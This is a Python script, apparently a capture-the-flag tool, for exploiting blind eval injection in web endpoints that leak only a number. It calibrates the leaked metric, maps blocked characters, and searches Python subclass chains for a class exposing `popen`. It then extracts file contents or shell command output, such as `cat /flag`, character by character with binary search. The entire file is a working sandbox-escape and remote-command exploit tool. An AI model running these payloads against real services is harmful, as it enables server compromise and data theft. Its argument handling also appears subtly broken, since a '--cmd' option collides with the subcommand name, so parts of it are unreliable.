#!/usr/bin/env python3
"""oracle_num —— 数值型盲 oracle 作业台:校准、过滤画像、找类链、逐字符回读。

定位:一类题把用户输入拼进 Python 表达式求值,但**不回显结果**,
只把一个数字(行数/长度/状态码)漏出来。此时人肉做三件事极慢:
  ① 判断哪个量等于返回值(行数?长度?);
  ② 逐个字符试(42 字符 × 90 字表 = 3780 次);
  ③ 在 `().__class__.__bases__[0].__subclasses__()` 里找带 os 的类(700 个,靠猜下标)。

本工具把这些固化成子命令:
  calibrate   用 0/1/2/10 四个探针判断 metric 是否线性、斜率多少;
  filter      映射哪些字符/结构被拦(黑名单 vs 语法错);
  findglobals 按名字/键探测类链,找到 __init__.__globals__ 含 popen/os 的类;
  extract     用 ord 二分(约 7 次/字符)把字符串表达式逐字读回。

设计要点:
  - 一律用 `1 if <cond> else 0` 做布尔化,只依赖"0 与 1 的 metric 不同";
  - metric 支持 --json-key(取 JSON 字段)、int(首个整数)、len(响应长度)、rows(行标记计数);
  - 不写死类下标,不写死文件路径。

用法:
  oracle_num.py calibrate --url-tmpl 'http://h/a?term={x}' --metric int --json-key n
  oracle_num.py filter    --url-tmpl 'http://h/a?term={x}' --metric int --json-key n
  oracle_num.py findglobals --url-tmpl ... --key popen
  oracle_num.py extract   --url-tmpl ... --str-expr 'open("/flag").read()' --max 80
  oracle_num.py extract   --url-tmpl ... --str-expr 'G["popen"]("cat /flag").read()' \\
        --globals-expr '<findglobals 输出的表达式>'

退出码:0=成功;1=oracle 不可用/未读全;2=参数问题。
"""
import argparse
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

UA = "Mozilla/5.0 (oracle_num)"


class Oracle:
    def __init__(self, tmpl, metric="int", json_key=None, cookie="", timeout=10,
                 rows_marker=None):
        self.tmpl = tmpl
        self.metric = metric
        self.json_key = json_key
        self.cookie = cookie
        self.timeout = timeout
        self.rows_marker = rows_marker or "<td>"
        self.v0 = None
        self.v1 = None

    def ask(self, expr):
        url = self.tmpl.replace("{x}", urllib.parse.quote(expr))
        h = {"User-Agent": UA}
        if self.cookie:
            h["Cookie"] = self.cookie
        try:
            r = urllib.request.urlopen(urllib.request.Request(url, headers=h),
                                       timeout=self.timeout)
            st, body = r.status, r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            st, body = e.code, e.read().decode("utf-8", "replace")
        except Exception as e:  # noqa: BLE001
            return -1, "", None
        return st, body, self.metric_of(st, body)

    def metric_of(self, st, body):
        if self.metric == "status":
            return st
        if self.metric == "len":
            return len(body)
        if self.metric == "rows":
            return body.count(self.rows_marker)
        if self.metric == "int":
            if self.json_key:
                try:
                    d = json.loads(body)
                    if isinstance(d, (int, float)):
                        return int(d)
                    if isinstance(d, dict) and self.json_key in d:
                        return int(d[self.json_key])
                except Exception:  # noqa: BLE001
                    pass
            m = re.search(r"-?\d+", body)
            return int(m.group(0)) if m else None
        return None

    def pred(self, cond):
        """把 '1 if 条件 else 0' 的 metric 映射成布尔。"""
        if self.v0 is None or self.v1 is None:
            self.calibrate()
        st, body, v = self.ask(f"1 if {cond} else 0")
        if v is None:
            return None
        return v == self.v1

    def calibrate(self):
        vals = {}
        for k in (0, 1, 2, 10):
            st, body, v = self.ask(str(k))
            vals[k] = v
        self.v0, self.v1 = vals[0], vals[1]
        return vals


def need_ok(vals):
    """校准是否可用:0 与 1 必须可区分。"""
    return vals.get(0) is not None and vals.get(1) is not None and vals[0] != vals[1]


# ---------------- 子命令 ----------------
def cmd_calibrate(a):
    o = Oracle(a.url_tmpl, a.metric, a.json_key, a.cookie, a.timeout, a.rows_marker)
    vals = o.calibrate()
    print(f"metric={a.metric} 探针 0/1/2/10 → {vals}")
    if not need_ok(vals):
        print("[-] 0 与 1 不可区分:换 --metric(len/int/rows/status)或 --json-key")
        return 1
    diffs = [vals[1] - vals[0], vals[2] - vals[1]]
    linear = len(set(diffs)) == 1
    print(f"[+] 可用。0→{vals[0]} 1→{vals[1]} 斜率={'一致(线性)' if linear else '不一致(只做布尔化)'}")
    print("    下一步:filter → findglobals → extract")
    return 0


def cmd_filter(a):
    o = Oracle(a.url_tmpl, a.metric, a.json_key, a.cookie, a.timeout, a.rows_marker)
    vals = o.calibrate()
    if not need_ok(vals):
        print("[-] oracle 不可用", file=sys.stderr)
        return 1
    benign = o.pred("1")  # 恒真,基线
    allowed, blocked = [], []
    chars = "{}():[]\"'._%$#&|;<>*/\\+-=, \t!@^~`"
    for c in chars:
        # 探针:1 与 2 之间插入该字符,若被拦则 metric 缺失或落到错误类
        expr = f"1 if (1{c}1)>=0 else 0" if c in "+-*/%<>&|^" else f"1 if 'A{c}B'>'' else 0"
        st, body, v = o.ask(expr)
        if v is None:
            blocked.append(c)
        elif v != vals[1]:
            blocked.append(c)
        else:
            allowed.append(c)
    print(f"[+] 允许字符: {''.join(allowed)!r}")
    print(f"[!] 被拦/报错: {''.join(blocked)!r}")
    print("    提示:被拦的字符若是 {} 说明模板注入被禁,转 SSTI 探测;若是引号/括号被拦,")
    print("          用 getattr/format/chr 构造名字,不要硬拼字面量。")
    return 0


GLOBALS_TPL = '().__class__.__bases__[0].__subclasses__()[{i}].__init__.__globals__'


def cmd_findglobals(a):
    o = Oracle(a.url_tmpl, a.metric, a.json_key, a.cookie, a.timeout, a.rows_marker)
    vals = o.calibrate()
    if not need_ok(vals):
        print("[-] oracle 不可用", file=sys.stderr)
        return 1
    key = a.key
    # 1) 先按类名找(名字型线索更快),2) 再按键找(最可靠)
    name_hit = None
    for i in range(0, a.max_class):
        r = o.pred(f"(lambda: '{a.name_hint}' in ().__class__.__bases__[0].__subclasses__()[{i}].__name__)()")
        if r:
            name_hit = i
            print(f"[+] 类名含 {a.name_hint!r} 的下标: {i}")
            break
    found = []
    order = ([name_hit] if name_hit is not None else []) + \
            [i for i in range(0, a.max_class) if i != name_hit]
    for i in order:
        # 注意:表达式里不能出现字面量花括号({} 常被题目的过滤器拦掉),用 dict()
        g = GLOBALS_TPL.format(i=i)
        r = o.pred(f"(lambda g: {key!r} in g)({g} if hasattr({g},'__contains__') else dict())")
        if r:
            found.append(i)
            print(f"[+] 下标 {i} 的 __init__.__globals__ 含 {key!r} → {GLOBALS_TPL.format(i=i)}")
            if not a.all:
                break
    if not found:
        print(f"[-] 0..{a.max_class} 没找到含 {key!r} 的类;试 --key system 或 --name-hint wrap")
        return 1
    print(f"\n[+] 用法示例:\n  --globals-expr '{GLOBALS_TPL.format(i=found[0])}'")
    return 0


def _bsearch(o, cond_fn, lo, hi):
    """找最小满足 cond 的整数(cond 单调 true 于 >= 答案)。"""
    while lo < hi:
        mid = (lo + hi) // 2
        r = cond_fn(mid)
        if r is None:
            return None
        if r:
            hi = mid
        else:
            lo = mid + 1
    return lo


def cmd_extract(a):
    o = Oracle(a.url_tmpl, a.metric, a.json_key, a.cookie, a.timeout, a.rows_marker)
    vals = o.calibrate()
    if not need_ok(vals):
        print("[-] oracle 不可用", file=sys.stderr)
        return 1
    S = a.str_expr
    if a.globals_expr:
        S = f"{a.globals_expr}[{a.popen_key!r}]({a.cmd!r}).read()" if a.cmd else S
    # 长度
    # _bsearch 的语义:cond 在 mid >= 答案 时为真 → 返回"最小满足 cond 的整数"
    n = _bsearch(o, lambda mid: o.pred(f"len({S}) <= {mid}"), 0, a.max_len)
    if n is None:
        print("[-] 长度探测失败(len 表达式求值异常)")
        return 1
    if n == a.max_len:
        print(f"[!] 长度达到上限 {a.max_len},可能没读全;加大 --max-len")
    print(f"[+] 长度 {n}")
    out = []
    for i in range(n):
        # 先确认字符在下界之上
        ok = o.pred(f"ord(({S})[{i}]) > {a.lo - 1}")
        if not ok:
            out.append("?")
            print("".join(out), flush=True)
            continue
        c = _bsearch(o, lambda mid: o.pred(f"ord(({S})[{i}]) <= {mid}"), a.lo, a.hi)
        out.append(chr(c) if c and c <= a.hi else "?")
        print("".join(out), flush=True)
    print(f"\n[{'+]' if '?' not in ''.join(out) else '!]'} RESULT: {''.join(out)}")
    return 0 if "?" not in "".join(out) else 1


# ---------------- selftest ----------------
def selftest():
    import threading
    from http.server import BaseHTTPRequestHandler, HTTPServer

    SECRET = "flag{selftest-oracle}"

    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            expr = q.get("x", [""])[0]
            if any(ch in expr for ch in "{}"):
                body, code = b'{"err":"forbidden char"}', 400
            else:
                try:
                    v = eval(expr, {"__builtins__": __builtins__,   # noqa: S307 - 自检用
                                    "SECRET": SECRET})
                    if isinstance(v, str):
                        v = len(v)
                    body, code = json.dumps({"n": int(v)}).encode(), 200
                except Exception as e:  # noqa: BLE001
                    body, code = json.dumps({"err": type(e).__name__}).encode(), 500
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *a):
            pass

    srv = HTTPServer(("127.0.0.1", 0), H)
    port = srv.server_address[1]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    tmpl = f"http://127.0.0.1:{port}/q?x={{x}}"

    ns = argparse.Namespace(url_tmpl=tmpl, metric="int", json_key="n", cookie="",
                            timeout=5, rows_marker=None, max_class=900,
                            key="popen", name_hint="wrap", all=False,
                            str_expr="SECRET", globals_expr=None, cmd=None,
                            popen_key="popen", max_len=64, lo=1, hi=0x10FFFF)
    print("== calibrate")
    rc1 = cmd_calibrate(ns)
    print("\n== filter")
    rc2 = cmd_filter(ns)
    print("\n== findglobals")
    rc3 = cmd_findglobals(ns)
    print("\n== extract")
    ns2 = argparse.Namespace(**vars(ns))
    ns2.hi = 255
    rc4 = cmd_extract(ns2)
    ok = (rc1 == 0 and rc2 == 0 and rc3 == 0 and rc4 == 0)
    print(f"\n[{'PASS' if rc1 == 0 else 'FAIL'}] calibrate")
    print(f"[{'PASS' if rc2 == 0 else 'FAIL'}] filter(应报 {{ }} 被拦)")
    print(f"[{'PASS' if rc3 == 0 else 'FAIL'}] findglobals(应找到 os._wrap_close)")
    print(f"[{'PASS' if rc4 == 0 else 'FAIL'}] extract(应读回 {SECRET})")
    srv.shutdown()
    print(f"selftest {'OK' if ok else 'FAILED'}")
    return 0 if ok else 1


def main():
    if "--selftest" in sys.argv:
        return selftest()
    ap = argparse.ArgumentParser(description="数值型盲 oracle 作业台")
    sub = ap.add_subparsers(dest="cmd")

    def common(sp):
        sp.add_argument("--url-tmpl", required=True, help="含 {x} 占位")
        sp.add_argument("--metric", default="int", choices=["int", "len", "rows", "status"])
        sp.add_argument("--json-key", default=None)
        sp.add_argument("--rows-marker", default=None)
        sp.add_argument("--cookie", default="")
        sp.add_argument("--timeout", type=float, default=10)

    p1 = sub.add_parser("calibrate")
    common(p1)
    p2 = sub.add_parser("filter")
    common(p2)
    p3 = sub.add_parser("findglobals")
    common(p3)
    p3.add_argument("--key", default="popen")
    p3.add_argument("--name-hint", default="wrap")
    p3.add_argument("--max-class", type=int, default=800)
    p3.add_argument("--all", action="store_true")
    p4 = sub.add_parser("extract")
    common(p4)
    p4.add_argument("--str-expr", default=None, help="返回字符串的 Python 表达式")
    p4.add_argument("--globals-expr", default=None,
                    help="findglobals 输出的 __globals__ 表达式;配合 --cmd 直接读命令输出")
    p4.add_argument("--popen-key", default="popen")
    p4.add_argument("--cmd", default=None)
    p4.add_argument("--max-len", type=int, default=128)
    p4.add_argument("--lo", type=int, default=1)
    p4.add_argument("--hi", type=int, default=0x10FFFF)
    a = ap.parse_args()
    if not a.cmd:
        ap.print_help()
        return 2
    if a.cmd == "extract" and not (a.str_expr or (a.globals_expr and a.cmd)):
        print("[-] extract 需要 --str-expr 或 (--globals-expr + --cmd)", file=sys.stderr)
        return 2
    return {"calibrate": cmd_calibrate, "filter": cmd_filter,
            "findglobals": cmd_findglobals, "extract": cmd_extract}[a.cmd](a)


if __name__ == "__main__":
    sys.exit(main())
